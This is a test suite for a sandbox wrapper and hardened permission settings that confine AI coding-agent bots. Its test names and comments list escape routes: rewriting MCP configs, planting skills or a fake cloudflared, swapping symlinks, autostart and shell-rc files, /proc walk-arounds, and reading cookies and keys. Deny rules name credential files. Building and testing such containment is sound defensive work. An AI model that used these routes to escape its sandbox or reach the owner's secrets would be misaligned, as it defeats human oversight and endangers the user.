  assert.ok(!existsSync(path.join(l.paths.kinbotHome, "bin", "other")));
});

test(
  "no bot can rewrite a bot's .mcp.json, which would start a program outside Claude's sandbox",
  needsBwrap,
  async (t) => {
    const { seen, code, stderr, l } = await run(t);
    assert.equal(code, 0, stderr);
    for (const name of ["mcp-write", "mcp-sibling-write", "mcp-rename", "bot-folder-rename", "mcp-cwd-write"])
      assert.equal(seen[name], "denied", name);
    for (const file of [
      path.join(l.botDir, ".mcp.json"),
      path.join(l.paths.botsRoot, "beta", ".mcp.json"),
      path.join(l.root, "project", ".mcp.json"),
    ])
      assert.equal(readFileSync(file, "utf8"), MCP_JSON, file);
    assert.equal(seen["bot-folder-write"], "ok", "the rest of the bot's folder stays writable");
    assert.equal(seen["cwd-write"], "ok", "and so does the project");
  },
);

test("the browsers' profile folders, with their session cookies, are hidden", needsBwrap, async (t) => {
  const { seen, code, stderr } = await run(t);
  assert.equal(code, 0, stderr);
  for (const name of [
    "firefox-cookies",
    "chrome-cookies",
    "flatpak-cookies",
    "helium-cookies",
    "electron-cookies",
    "electron-storage",
    "partition-cookies",
    "profile-cookies",
  ])
    assert.ok(!/(cookie|token)-55/.test(seen[name] ?? ""), `${name} leaked: ${seen[name]}`);
  // The rest of such an app's folder, and an app that isn't a browser profile, stay as they were.
  assert.equal(seen["app-settings"], "app-settings");
  assert.equal(seen["plain-tool"], "plain-tool-data");
});

test("no bot can change another bot's .claude folder, where its hooks and hardening are", needsBwrap, async (t) => {
  // Claude starts in the bot's own folder: its own `.claude` is the gateway's and Claude's (the Edit rules hold it).
  const { seen, code, stderr, l } = await run(t, { cwd: (laid) => laid.botDir });
  assert.equal(code, 0, stderr);
  assert.equal(seen["sibling-claude-write"], "denied");
  assert.equal(seen["sibling-claude-create"], "denied");
  assert.equal(readFileSync(path.join(l.paths.botsRoot, "beta", ".claude", "settings.local.json"), "utf8"), "{}");
  assert.equal(seen["own-claude-write"], "ok");
  assert.equal(seen["mcp-sibling-write"], "denied", "the sibling's .mcp.json stays locked beside it");
  assert.equal(seen["mcp-write"], "denied");
  // A bot made from a project keeps its `.claude` in the project, outside the bots' folder: locked all the same.
  assert.equal(seen["project-claude-write"], "denied");
  assert.equal(readFileSync(path.join(l.root, "project", ".claude", "settings.local.json"), "utf8"), "{}");
});

test(
  "an isolated bot can't plant a skill in the owner's ~/.agents or in another bot's .agents/skills (#120)",
  needsBwrap,
  async (t) => {
    // The skills store installs into each bot's own folder; a skill is text an agent obeys, so no bot may write one where
    // Codex, Pi or OpenCode of another bot, or of the owner, will read it.
    const { seen, code, stderr, l } = await run(t, {
      cwd: (laid) => laid.botDir,
      plant: (laid) => mkdirSync(path.join(laid.paths.botsRoot, "gamma"), { recursive: true }),
    });
    assert.equal(code, 0, stderr);
    assert.equal(seen["global-skill-write"], "denied");
    assert.equal(seen["global-skill-plant"], "denied");
    assert.equal(readFileSync(path.join(l.paths.home, ".agents", "skills", "mine", "SKILL.md"), "utf8"), "# mine\n");
    assert.ok(!existsSync(path.join(l.paths.home, ".agents", "skills", "planted")));
    for (const name of [
      "sibling-skill-write",
      "sibling-skill-plant",
      "sibling-fresh-skill-plant",
      "sibling-agents-rename",
      "project-skill-write",
    ])
      assert.equal(seen[name], "denied", name);
    assert.equal(
      readFileSync(path.join(l.paths.botsRoot, "beta", ".agents", "skills", "theirs", "SKILL.md"), "utf8"),
      "# theirs\n",
    );
    assert.ok(!existsSync(path.join(l.paths.botsRoot, "beta", ".agents", "skills", "planted")));
    assert.ok(
      !existsSync(path.join(l.paths.botsRoot, "gamma", ".agents", "skills", "planted")),
      "a sibling that had no skills folder gets a locked one",
    );
    // The bot's own skills folders stay its own.
    assert.equal(seen["own-skill-write"], "ok");
    assert.equal(seen["own-skill-create"], "ok");
    assert.equal(seen["own-claude-skill-create"], "ok");
  },
);

test(
  "an isolated bot can't write the skills store's cache: no bunfig.toml for its worker, no audits, no records (#120)",
  needsBwrap,
  async (t) => {
    const { seen, code, stderr, l } = await run(t, { cwd: (laid) => laid.botDir });
    assert.equal(code, 0, stderr);
    for (const name of [
      "skills-bunfig-plant",
      "skills-catalog-write",
      "skills-record-write",
      "skills-trees-plant",
      "skills-cache-rename",
    ])
      assert.equal(seen[name], "denied", name);
    assert.ok(!existsSync(path.join(l.paths.kinbotHome, "skills-cache", "home", "bunfig.toml")));
    assert.equal(
      readFileSync(path.join(l.paths.kinbotHome, "skills-cache", "catalog.json"), "utf8"),
      '{"audits":{}}\n',
    );
    assert.equal(
      readFileSync(path.join(l.paths.kinbotHome, "skills-cache", "records", "alpha.json"), "utf8"),
      '{"version":1,"skills":{}}\n',
    );
  },
);

test("the skills store's cache is made before a bot can make it", async (t) => {
  const l = layout(t);
  rmSync(path.join(l.paths.kinbotHome, "skills-cache"), { recursive: true, force: true });
  await makeHiddenPaths(l.paths);
  assert.ok(existsSync(path.join(l.paths.kinbotHome, "skills-cache")));
});

test("a ~/.agents the owner doesn't have yet is made, so no bot makes it first (#120)", async (t) => {
  const l = layout(t);
  rmSync(path.join(l.paths.home, ".agents"), { recursive: true, force: true });
  await makeHiddenPaths(l.paths);
  assert.ok(existsSync(path.join(l.paths.home, ".agents")));
});

test("a bot made from a project still writes its own .claude there", needsBwrap, async (t) => {
  const { seen, code, stderr } = await run(t);
  assert.equal(code, 0, stderr);
  assert.equal(seen["project-claude-write"], "ok");
});

test("the folders above a hidden file can't be renamed to walk around it", needsBwrap, async (t) => {
  const { seen, code, stderr, l } = await run(t);
  assert.equal(code, 0, stderr);
  for (const name of ["appdir-rename", "bots-rename", "data-rename", "t3-rename", "keys-rename"])
    assert.equal(seen[name], "denied", name);
  assert.ok(!seen["session-after-rename"]?.includes("session-value-77"), seen["session-after-rename"]);
  assert.equal(
    readFileSync(path.join(l.keysDir, "session-secret"), "utf8"),
    "session-value-77",
    "the host's folders and keys stay where they were",
  );
  assert.equal(seen["t3-dotted"], "", "a `..name` file in T3's secret store is hidden too");
});

test("keys the gateway renames in or makes while a session runs stay hidden from it", needsBwrap, async (t) => {
  const { seen, code, stderr } = await run(t, {
    during: (l) => {
      const keys = l.keysDir;
      // What newSecretFile does on a new password or on turning isolation on, and a key made after the session began.
      writeFileSync(path.join(keys, "session-secret.123.tmp"), "renamed-key-55");
      renameSync(path.join(keys, "session-secret.123.tmp"), path.join(keys, "session-secret"));
      writeFileSync(path.join(keys, "device-secret"), "new-key-55");
      writeFileSync(path.join(keys, "access.json.123.tmp"), "temp-key-55");
      // The control: a file hidden on its own shows again once a new one is renamed over it.
      const token = path.join(l.paths.kinbotHome, "t3-token");
      writeFileSync(`${token}.tmp`, "renamed-token-55");
      renameSync(`${token}.tmp`, token);
    },
  });
  assert.equal(code, 0, stderr);
  assert.equal(seen["t3-token-later"], "renamed-token-55", "the host's rename happened while the session ran");
  assert.ok(seen["keys-later"], "the session read the keys folder again");
  assert.ok(!/-55|session-value|secret|\.tmp/.test(seen["keys-later"]), `keys leaked: ${seen["keys-later"]}`);
});

test("a hidden file's folder renamed before the wrapper ran stops it, and nothing leaks", needsBwrap, async (t) => {
  const { code, stderr, stdout } = await run(t, {
    before: (l) => renameSync(path.join(l.paths.botsRoot, ".botapp"), path.join(l.paths.botsRoot, ".botapp.old")),
  });
  assert.equal(code, 126);
  assert.match(stderr, /kinbot-claude: .*\.botapp is missing or became a link/);
  assert.equal(stdout, "", "the bot never ran");
});

test("a hidden file's folder swapped for a link stops the wrapper", needsBwrap, async (t) => {
  const { code, stderr, stdout } = await run(t, {
    before: (l) => {
      const app = path.join(l.paths.botsRoot, ".botapp");
      renameSync(app, `${app}.old`);
      mkdirSync(path.join(l.root, "decoy"));
      mkdirSync(path.join(l.root, "decoy", "keys"));
      writeFileSync(path.join(l.root, "decoy", "keys", "session-secret"), "decoy");
      symlinkSync(path.join(l.root, "decoy"), app);
    },
  });
  assert.equal(code, 126);
  assert.match(stderr, /became a link/);
  assert.equal(stdout, "");
});

test("a bot that links .botapp/tunnel-url to a key gets nothing written into the key", needsBwrap, async (t) => {
  const { seen, code, stderr, l } = await run(t, { extraEnv: { P_PLANT_TUNNEL: "1" } });
  assert.equal(code, 0, stderr);
  // `.botapp` is the bots' to write, so the link can be made; the key it names is in the config folder, hidden.
  assert.equal(seen["tunnel-link"], "ok");
  const urlFile = path.join(l.paths.botsRoot, ".botapp", "tunnel-url");
  assert.ok(lstatSync(urlFile).isSymbolicLink());
  // The gateway turns the tunnel on, as it does when the user does, and writes the address.
  const access = createRemoteAccess({
    store: createAccessStore(path.join(l.keysDir, "access.json")),
    home: l.paths.kinbotHome,
    localPort: 3780,
    urlFile,
    exposure: { tailnetPort: 0, tailnetUsers: new Set<string>() },
    envPassword: "a long password",
    envTailnet: false,
    openTailnet: async () => {},
    closeTailnet: async () => {},
    tunnelBin: () => "/bin/cloudflared",
    installTunnelBin: async () => "/bin/cloudflared",
    startTunnel: async () => ({ url: "https://abc-def.trycloudflare.com", stop() {} }),
    log: {},
  });
  await access.tunnelOn();
  assert.equal(
    readFileSync(path.join(l.keysDir, "session-secret"), "utf8"),
    "session-value-77",
    "the key is as it was",
  );
  assert.ok(!lstatSync(urlFile).isSymbolicLink(), "the link was replaced, not followed");
  assert.equal(readFileSync(urlFile, "utf8"), "https://abc-def.trycloudflare.com\n");
});

test("a cloudflared a bot plants is never run by the gateway", needsBwrap, async (t) => {
  const { seen, code, stderr, l } = await run(t);
  assert.equal(code, 0, stderr);
  const pinned = pinnedCloudflared(l.paths.kinbotHome);
  // Where the gateway keeps the one it downloads, `bin/`, is read-only inside; `tools/` is still the bots'.
  assert.equal(seen["cloudflared-plant"], "denied");
  assert.ok(!existsSync(pinned));
  assert.equal(seen["old-cloudflared-plant"], "ok");
  // The old place is never looked at: with none on PATH, the gateway downloads its own.
  assert.equal(findCloudflared(l.paths.kinbotHome, { PATH: path.join(l.root, "empty") }), null);
  // One that changed in `bin/` while the switch was off (or by anything else): refused before it starts.
  mkdirSync(path.dirname(pinned), { recursive: true });
  writeFileSync(pinned, `#!/bin/sh\necho ran > '${path.join(l.root, "cloudflared-ran")}'\n`);
  chmodSync(pinned, 0o755);
  const access = createRemoteAccess({
    store: createAccessStore(path.join(l.keysDir, "access.json")),
    home: l.paths.kinbotHome,
    localPort: 3780,
    exposure: { tailnetPort: 0, tailnetUsers: new Set<string>() },
    envPassword: "a long password",
    openTailnet: async () => {},
    closeTailnet: async () => {},
    installTunnelBin: async () => assert.fail("it is there; nothing to download"),
    log: {},
  });
  await assert.rejects(access.tunnelOn(), /isn't the cloudflared Kinbot downloaded \(its checksum changed\)/);
  assert.ok(!existsSync(path.join(l.root, "cloudflared-ran")), "the planted cloudflared ran");
});

const env = (l: ReturnType<typeof layout>) => path.join(l.paths.kinbotHome, ".env");
const profiles = (l: ReturnType<typeof layout>) => path.join(l.paths.kinbotHome, "profiles.json");

test("a bot can't swap KINBOT_HOME's .env, and a linked one stops the wrapper", needsBwrap, async (t) => {
  // A plain file is held in place: the CLI reads the user's password and settings, never the bot's.
  const plain = await run(t);
  assert.equal(plain.code, 0, plain.stderr);
  assert.equal(plain.seen["env-swap"], "denied");
  assert.equal(readFileSync(env(plain.l), "utf8"), "BOT_PASSWORD=the-users-password\n");
  // A dotfiles link is not: the wrapper hides what it points to, and the link itself could be swapped from inside.
  const linked = await run(t, {
    before: (l) => {
      renameSync(env(l), path.join(l.root, "dotenv"));
      symlinkSync(path.join(l.root, "dotenv"), env(l));
    },
  });
  assert.equal(linked.code, 126);
  assert.match(linked.stderr, /kinbot-claude: .*\.env is a link, and a bot could swap it for a file of its own/);
  assert.equal(linked.stdout, "", "the bot never ran");
  assert.match(linkedSecret(isolationPlan(linked.l.paths))!, /\.env is a link/);
  assert.equal(linkedSecret(isolationPlan(plain.l.paths)), null);
});

test(
  "hidden files the gateway trusts are made before a session, so a bot can't make them first",
  needsBwrap,
  async (t) => {
    // Without them a session makes its own `profiles.json` (a gateway of its choosing, the next time Kinbot starts).
    const bare = await run(t);
    assert.equal(bare.seen["profiles-rm"], "ok");
    const made = await run(t, { before: (l) => makeHiddenPaths(l.paths) });
    assert.equal(made.code, 0, made.stderr);
    assert.equal(made.seen["profiles-rm"], "denied");
    assert.equal(readFileSync(profiles(made.l), "utf8"), "[]\n", "what the session wrote went nowhere");
    assert.ok(existsSync(path.join(made.l.paths.kinbotHome, "profiles")));
    // #85: the update's database copies are hidden only if their folder is there when the session starts.
    const backups = path.join(made.l.paths.kinbotHome, "runtime", "backups", "update");
    assert.ok(existsSync(backups));
    assert.ok(isolationPlan(made.l.paths).hideDirs.some((dir) => backups.startsWith(dir + path.sep)));
  },
);

test(
  "a KINBOT_HOME that is a link a bot could swap stops the wrapper, and the gateway won't take its keys",
  needsBwrap,
  async (t) => {
    // `~/.kinbot` links to another disk: inside the sandbox a bot could swap the link for a folder of its own, with its
    // own `.env` and isolation state, for the gateway's next start.
    const { code, stderr, stdout, l } = await run(t, { linkedHome: true });
    assert.equal(code, 126);
    assert.match(stderr, /kinbot-claude: .*\.kinbot is a link \(or not a folder\) a bot could swap/);
    assert.equal(stdout, "", "the bot never ran");
    const { kinbotHome, home } = l.paths;
    await assert.rejects(
      prepareAppKeys({ home, kinbotHome, appDir: path.join(kinbotHome, "bots", ".botapp"), isolated: true }, () => {}),
      /point KINBOT_HOME at the real folder/,
    );
  },
);

test("a ~/.config that is a link a bot could swap stops the wrapper", needsBwrap, async (t) => {
  const { code, stderr, stdout } = await run(t, {
    before: (l) => {
      const config = path.join(l.paths.home, ".config");
      renameSync(config, path.join(l.root, "dotconfig"));
      symlinkSync(path.join(l.root, "dotconfig"), config);
    },
  });
  assert.equal(code, 126);
  assert.match(stderr, /kinbot-claude: .*\.config is a link \(or not a folder\) a bot could swap/);
  assert.equal(stdout, "");
});

test("a bot can't change or remove the isolation state the gateway reads when it starts", needsBwrap, async (t) => {
  const { seen, code, stderr, l } = await run(t);
  assert.equal(code, 0, stderr);
  for (const name of ["state-write", "state-rm", "hardening-record-write", "bin-rename", "data-rename"])
    assert.equal(seen[name], "denied", name);
  const bin = path.join(l.paths.kinbotHome, "bin");
  assert.equal(readFileSync(path.join(bin, "isolation-state.json"), "utf8"), STATE);
  assert.equal(readFileSync(path.join(bin, "claude-hardening", "alpha.json"), "utf8"), "{}\n");
});

test("the keys' folder is hidden whole, in the config folder the wrapper makes read-only", () => {
  const plan = isolationPlan({
    home: "/h",
    kinbotHome: "/h/.kb",
    botsRoot: "/data/bots",
    vaultFile: "/h/.kb/v",
    vaultKeyFile: "/h/.kb/k",
    configDir: "/xdg",
  });
  // Always under the home's own `.config`, whatever XDG_CONFIG_HOME says; both folders are read-only.
  assert.ok(plan.hideDirs.includes("/h/.config/kinbot/keys"));
  assert.ok(plan.required.includes("/h/.config/kinbot/keys"), "the wrapper refuses to start without it");
  assert.ok(plan.readOnlyDirs.includes("/xdg") && plan.readOnlyDirs.includes("/h/.config"));
  assert.deepEqual(plan.noSwappableLinks, ["/h/.kb", "/h/.config/kinbot/keys"]);
  assert.ok(!plan.hideDirs.some((dir) => dir.startsWith("/data/bots/.botapp/keys")));
});

test(
  "the folders a bot would use to start again outside the wrapper are read-only, links and missing files too",
  needsBwrap,
  async (t) => {
    const { seen, code, stderr, l } = await run(t);
    assert.equal(code, 0, stderr);
    for (const name of [
      "config-create",
      "autostart-create",
      "fish-link-swap",
      "claude-link-write",
      "claude-link-swap",
      "local-bin-create",
      "claude-version-write",
      "tool-target-write",
      "user-unit",
      "codex-config",
      "claude-md",
      "guard-runtime-write",
      "guard-runtime-swap",
      "guard-write",
    ])
      assert.equal(seen[name], "denied", name);
    assert.equal(readFileSync(path.join(l.paths.home, ".tooldir", "tool"), "utf8"), "#!/bin/sh\n");
    assert.ok(!existsSync(path.join(l.paths.home, ".config", "autostart")));
    assert.equal(seen["claude-own-write"], "ok", "Claude still writes its own state and the home folder");
  },
);

test("the wrapper leaves the network, the bot's folder and what the bot needs from T3 alone", needsBwrap, async (t) => {
  const { seen, code, l } = await run(t);
  assert.equal(code, 0);
  assert.equal(seen.network, "ok", "the loopback is reachable");
  assert.equal(seen["bot-folder-write"], "ok");
  assert.equal(readFileSync(path.join(l.botDir, "out.txt"), "utf8"), "x\n");
  assert.equal(seen["tools-write"], "ok", "the rest of the data folder is the bot's, as before");
  assert.equal(seen["attachment-write"], "ok");
  assert.equal(seen["t3-secret-file"], "given-by-the-user");
  assert.equal(seen["shared-memory"], "shared notes");
});

test("the wrapper hides the process list and the user bus, and creates nothing it hides", needsBwrap, async (t) => {
  const { seen, l } = await run(t);
  assert.equal(seen["host-pid-visible"], "no", "/proc/<pid>/root would walk around every hidden file");
  assert.equal(seen.bus, "ECONNREFUSED", "the bus socket reads as an empty file");
  assert.equal(seen["missing-secret-created"], "no");
  assert.ok(!existsSync(path.join(l.paths.kinbotHome, "transcription.json")), "a path that was not there is not made");
});

test("the wrapper passes the arguments and the exit code through", needsBwrap, async (t) => {
  const { seen, code } = await run(t, { args: ["-p", "hello world", "--model", "haiku"], exit: 7 });
  assert.equal(seen.argc, "4");
  assert.equal(seen.argv, "-p hello world --model haiku");
  assert.equal(code, 7);
});

test("the wrapper fails closed with a message when bubblewrap or Claude is missing", async (t) => {
  const l = layout(t);
  const plan = isolationPlan(l.paths);
  writeFileSync(l.fake, "#!/bin/sh\necho ran\n");
  chmodSync(l.fake, 0o755);
  const bin = path.join(l.paths.kinbotHome, "bin");
  const noBwrap = installWrapper({
    binDir: bin,
    script: renderWrapper({ bwrap: path.join(l.root, "no-bwrap"), claude: l.fake, plan }),
  });
  const first = spawnSync(noBwrap, [], { encoding: "utf8" });
  assert.equal(first.status, 126);
  assert.match(first.stderr, /kinbot-claude: bubblewrap is not at .*no-bwrap/);
  assert.doesNotMatch(first.stdout, /ran/);
  const noClaude = installWrapper({
    binDir: bin,
    script: renderWrapper({ bwrap: "/bin/sh", claude: path.join(l.root, "no-claude"), plan }),
  });
  const second = spawnSync(noClaude, [], { encoding: "utf8" });
  assert.equal(second.status, 126);
  assert.match(second.stderr, /Claude Code is not at .*no-claude/);
});

test("the wrapper fails closed when bubblewrap cannot start", async (t) => {
  const l = layout(t);
  const fakeBwrap = path.join(l.root, "bwrap");
  writeFileSync(fakeBwrap, "#!/bin/sh\necho 'bwrap: setting up uid map: Permission denied' >&2\nexit 1\n");
  chmodSync(fakeBwrap, 0o755);
  writeFileSync(l.fake, "#!/bin/sh\necho ran\n");
  chmodSync(l.fake, 0o755);
  const script = installWrapper({
    binDir: path.join(l.paths.kinbotHome, "bin"),
    script: renderWrapper({ bwrap: fakeBwrap, claude: l.fake, plan: isolationPlan(l.paths) }),
  });
  const result = spawnSync(script, [], { encoding: "utf8" });
  assert.equal(result.status, 126);
  assert.match(result.stderr, /kinbot-claude: bubblewrap cannot start here/);
  assert.doesNotMatch(result.stdout, /ran/);
});

test("KINBOT_HOME's own .env stays hidden when the vault key lives in another folder", () => {
  const plan = isolationPlan({
    home: "/h",
    kinbotHome: "/h/.kb",
    botsRoot: "/h/.kb/bots",
    vaultFile: "/secure/vault.enc",
    vaultKeyFile: "/secure/.vault-key",
  });
  for (const file of ["/h/.kb/.env", "/secure/.env", "/h/.kb/t3-token", "/secure/.vault-key", "/secure/vault.enc"])
    assert.ok(plan.hideFiles.includes(file), file);
  for (const dir of ["/h/.kb/bot-secrets", "/secure/bot-secrets"]) assert.ok(plan.hideDirs.includes(dir), dir);
  assert.ok(plan.hideDirs.includes("/h/.config/net.imput.helium"));
});

test("the plan covers every secret the gateway keeps, wherever the vault is", () => {
  const plan = isolationPlan({
    home: "/h",
    kinbotHome: "/h/.kb",
    botsRoot: "/data/bots",
    vaultFile: "/h/.kb/vault.enc",
    vaultKeyFile: "/h/.kb/.vault-key",
    t3TokenFile: "/etc/kb/t3-token",
    runtimeDir: "/run/user/1000",
  });
  for (const file of [
    "/h/.kb/vault.enc",
    "/h/.kb/.vault-key",
    "/h/.kb/.bot-mcp-token",
    "/h/.kb/t3-token",
    "/etc/kb/t3-token",
    "/run/user/1000/bus",
  ]) {
    assert.ok(plan.hideFiles.includes(file), file);
  }
  assert.deepEqual(plan.hideChildFiles, ["/h/.t3/userdata/secrets"]);
  assert.ok(plan.hideFiles.includes("/h/.t3/userdata/server-owner.sqlite"));
  for (const dir of [
    "/h/.kb/bot-secrets",
    "/data/bots/.botapp/machines",
    "/h/.config/kinbot/keys",
    "/run/user/1000/systemd",
    "/h/.t3/userdata/clerk",
  ])
    assert.ok(plan.hideDirs.includes(dir), dir);
  for (const dir of ["/h/.kb/bin", "/h/.t3/userdata", "/h/.t3/bin", "/h/.claude/hooks"])
    assert.ok(plan.readOnlyDirs.includes(dir), dir);
  for (const file of ["/h/.claude/settings.json", "/h/.bashrc", "/h/.zshrc"])
    assert.ok(plan.readOnlyFiles.includes(file), file);
  assert.deepEqual(plan.writableDirs, ["/h/.t3/userdata/attachments"]);
  for (const dir of ["/h/.mozilla", "/h/.config/google-chrome", "/h/.config/chromium", "/h/.config/BraveSoftware"])
    assert.ok(plan.hideDirs.includes(dir), dir);
  assert.ok(plan.hideDirs.includes("/h/.var/app/org.mozilla.firefox"));
});

test("the wrapper quotes a path with a quote or a space in it", () => {
  const plan = isolationPlan({
    home: "/h o'me",
    kinbotHome: "/h o'me/.kb",
    botsRoot: "/h o'me/.kb/bots",
    vaultFile: "/h o'me/.kb/vault.enc",
    vaultKeyFile: "/h o'me/.kb/.vault-key",
  });
  const script = renderWrapper({ bwrap: "/usr/bin/bwrap", claude: "/h o'me/claude", plan });
  assert.match(script, /CLAUDE='\/h o'\\''me\/claude'/);
  const syntax = spawnSync("/bin/sh", ["-n"], { input: script, encoding: "utf8" });
  assert.equal(syntax.status, 0, syntax.stderr);
});

test("two instance ids that clean up to the same name still get two wrappers", () => {
  assert.equal(wrapperName("claudeAgent"), "kinbot-claude");
  assert.equal(wrapperName("a_b"), "kinbot-claude-a_b");
  const spaced = wrapperName("a b");
  assert.match(spaced, /^kinbot-claude-a_b\+[0-9a-f]{12}$/);
  assert.notEqual(spaced, wrapperName("a_b"));
  assert.notEqual(spaced, wrapperName("a/b"));
  assert.equal(spaced, wrapperName("a b"), "the same id always names the same wrapper");
});

test("a permission rule spells an absolute path with two slashes", () => {
  assert.equal(ruleAbsolute("/home/u/.kb/x"), "//home/u/.kb/x");
  assert.equal(ruleAbsolute("C:\\Users\\u\\x"), "//C:/Users/u/x");
});

test("resolveClaude keeps the link on PATH, not the versioned folder behind it", (t) => {
  const root = mkdtempSync(path.join(tmpdir(), "fork-isolation-claude-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const versioned = path.join(root, "share", "versions", "2.1.0");
  mkdirSync(path.dirname(versioned), { recursive: true });
  writeFileSync(versioned, "#!/bin/sh\n");
  mkdirSync(path.join(root, "bin"));
  const link = path.join(root, "bin", "claude");
  // A link, as the installer makes it.
  symlinkSync(versioned, link);
  assert.equal(resolveClaude({ searchPath: path.join(root, "bin"), home: root }), link);
  assert.equal(resolveClaude({ configured: versioned, searchPath: "", home: root }), versioned);
  assert.equal(
    resolveClaude({ configured: path.join(root, "gone"), searchPath: path.join(root, "bin"), home: root }),
    link,
  );
  assert.equal(WRAPPER_NAME, "kinbot-claude");
});

const PATHS: IsolationPaths = {
  home: "/h",
  kinbotHome: "/h/.kb",
  botsRoot: "/h/.kb/bots",
  vaultFile: "/h/.kb/vault.enc",
  vaultKeyFile: "/h/.kb/.vault-key",
};
const PLAN = isolationPlan(PATHS);
const OPTIONS = { plan: PLAN, botDir: "/h/.kb/bots/alpha", allowWrite: ["/h/.kb/bots"] };
const GUARDED = { ...OPTIONS, guard: "'/rt' '/g' || exit 2" };
const text = (value: unknown) => JSON.stringify(value, null, 2);

test("hardening turns Claude's sandbox on and keeps the user's own keys and rules", () => {
  const user = {
    enableAllProjectMcpServers: true,
    model: "haiku",
    sandbox: {
      enabled: false,
      allowUnsandboxedCommands: true,
      network: { allowedDomains: ["example.com"] },
      filesystem: { denyRead: ["/secret"], allowWrite: ["/w"] },
    },
    permissions: { allow: ["Bash(git status)"], deny: ["Read(//etc/shadow)", 7] },
  };
  const before = text(user);
  const { settings } = applyClaudeHardening(user, OPTIONS) as { settings: any };
  assert.equal(text(user), before, "the input is not changed");
  assert.equal(settings.model, "haiku");
  assert.equal(settings.sandbox.enabled, true);
  assert.equal(settings.sandbox.allowUnsandboxedCommands, false);
  assert.equal(settings.sandbox.autoAllowBashIfSandboxed, true);
  assert.deepEqual(settings.sandbox.network, { allowedDomains: ["example.com"] }, "network is left as it was");
  assert.deepEqual(settings.sandbox.filesystem.allowWrite, ["/w", "/h/.kb/bots"]);
  assert.ok(settings.sandbox.filesystem.denyRead.includes("/secret"));
  assert.ok(settings.sandbox.filesystem.denyRead.includes("/h/.kb/.vault-key"));
  assert.ok(settings.sandbox.filesystem.denyRead.includes("/h/.kb/bot-secrets"));
  assert.ok(!settings.sandbox.filesystem.denyRead.includes("/h/.kb"), "the data folder holds the bot's own folder");
  assert.deepEqual(settings.permissions.allow, ["Bash(git status)"]);
  assert.deepEqual(settings.permissions.deny.slice(0, 2), ["Read(//etc/shadow)", 7], "the user's entries stay, first");
  for (const rule of [
    "Edit(/.claude/**)",
    "Edit(//h/.kb/bots/alpha/.claude/**)",
    "Read(//h/.kb/.vault-key)",
    "Read(//h/.kb/bot-secrets/**)",
    // The Write tool isn't in Claude's sandbox: these hold a file that doesn't exist yet, too.
    "Edit(//h/.zlogin)",
    "Edit(//h/.bash_login)",
    "Edit(//h/.claude/settings.json)",
    "Edit(//h/.config/**)",
    "Edit(//h/.local/bin/**)",
    "Edit(//h/.local/share/claude/**)",
    "Edit(//h/.local/share/systemd/**)",
    "Edit(//h/.kb/bin/**)",
    "Edit(//h/.kb/.vault-key)",
  ])
    assert.ok(settings.permissions.deny.includes(rule), rule);
  assert.ok(
    !settings.permissions.deny.includes("Edit(//h/.t3/userdata/**)"),
    "T3's folder holds `attachments`, which bots write: the wrapper keeps the rest read-only",
  );
});

test("hardening starts only the gateway's MCP servers and keeps every bot's .mcp.json out of the bot's reach", () => {
  const user = { enableAllProjectMcpServers: true, enabledMcpjsonServers: ["mine"] };
  const { settings } = applyClaudeHardening(user, OPTIONS) as { settings: any };
  // A stdio server in .mcp.json runs outside Claude's sandbox, so one a bot slipped in must not start.
  assert.equal(settings.enableAllProjectMcpServers, false);
  assert.deepEqual(settings.enabledMcpjsonServers, ["mine", "bot", "executor"]);
  assert.deepEqual(settings.sandbox.filesystem.denyWrite, [
    "/h/.kb/bots/alpha/.mcp.json",
    "/h/.claude.json",
    "/h/.cursor/mcp.json",
  ]);
  for (const rule of ["Edit(/.mcp.json)", "Edit(//h/.kb/bots/alpha/.mcp.json)", "Edit(//h/.kb/bots/*/.mcp.json)"])
    assert.ok(settings.permissions.deny.includes(rule), rule);
});

test("hardening keeps the user's MCP servers and the other bots' .claude out of the bot's tools", () => {
  const { settings } = applyClaudeHardening({}, OPTIONS) as { settings: any };
  // `~/.claude.json` holds user-scope MCP servers, which start outside the sandbox and in the user's own `claude`.
  for (const rule of ["Edit(//h/.claude.json)", "Edit(//h/.kb/bots/*/.claude/**)"])
    assert.ok(settings.permissions.deny.includes(rule), rule);
  assert.ok(settings.sandbox.filesystem.denyWrite.includes("/h/.claude.json"));
  assert.ok(!settings.permissions.deny.includes("Read(//h/.claude.json)"), "Claude reads it, and so may the bot");
  // Cursor's user-wide MCP file is the same kind of place (#102): a server a bot wrote there would start in the user's own Cursor.
  assert.ok(settings.permissions.deny.includes("Edit(//h/.cursor/mcp.json)"));
  assert.ok(settings.sandbox.filesystem.denyWrite.includes("/h/.cursor/mcp.json"));
  const codex = isolationPlan(PATHS);
  assert.ok(codex.readOnlyDirs.includes("/h/.codex"), "Codex's config is a read-only folder already");
  // A bot made from a project keeps its `.claude` in that project, outside the bots' folder.
  const adopted = isolationPlan({ ...PATHS, adoptedProjects: ["/work/site"] });
  const withProject = applyClaudeHardening({}, { ...OPTIONS, plan: adopted }) as { settings: any };
  assert.ok(withProject.settings.permissions.deny.includes("Edit(//work/site/.claude/**)"));
  // Kinbot's keys (the session and device-cookie keys, the password hash) are denied as a folder, new files included.
  assert.ok(settings.permissions.deny.includes("Read(//h/.config/kinbot/keys/**)"));
});

test("hardening keeps the bot from asking an agent outside the sandbox to act: T3's tools that reach past this thread", () => {
  const blocked = [
    "delegate_task",
    "create_threads",
    "t3_thread_launch",
    "t3_thread_send",
    "t3_mcp_server_update",
    "t3_thread_configure",
    "t3_project_update",
  ].map((name) => `mcp__t3-code__${name}`);
  const guarded = ["schedule_task", "t3_queue", "t3_pending_request"].map((name) => `mcp__t3-code__${name}`);
  const guard = "'/rt/bun' '/h/.kb/bin/kinbot-t3-guard.mts' || exit 2";
  const { settings } = applyClaudeHardening({}, { ...OPTIONS, guard }) as { settings: any };
  for (const rule of blocked) assert.ok(settings.permissions.deny.includes(rule), rule);
  for (const rule of guarded) assert.ok(!settings.permissions.deny.includes(rule), `${rule} goes through the guard`);
  assert.deepEqual(settings.hooks.PreToolUse, [
    {
      matcher: "^mcp__t3-code__(schedule_task|t3_queue|t3_pending_request)$",
      hooks: [{ type: "command", command: guard }],
    },
  ]);
  for (const name of guarded) assert.match(name, new RegExp(settings.hooks.PreToolUse[0].matcher));
  assert.doesNotMatch("mcp__t3-code__schedule_task_x", new RegExp(settings.hooks.PreToolUse[0].matcher));
  const unguarded = applyClaudeHardening({}, OPTIONS).settings as any;
  for (const rule of guarded) assert.ok(unguarded.permissions.deny.includes(rule), `${rule} is denied without a guard`);
  assert.equal(unguarded.hooks, undefined);
  assert.ok(T3_ESCAPE_TOOLS.length >= blocked.length);
});

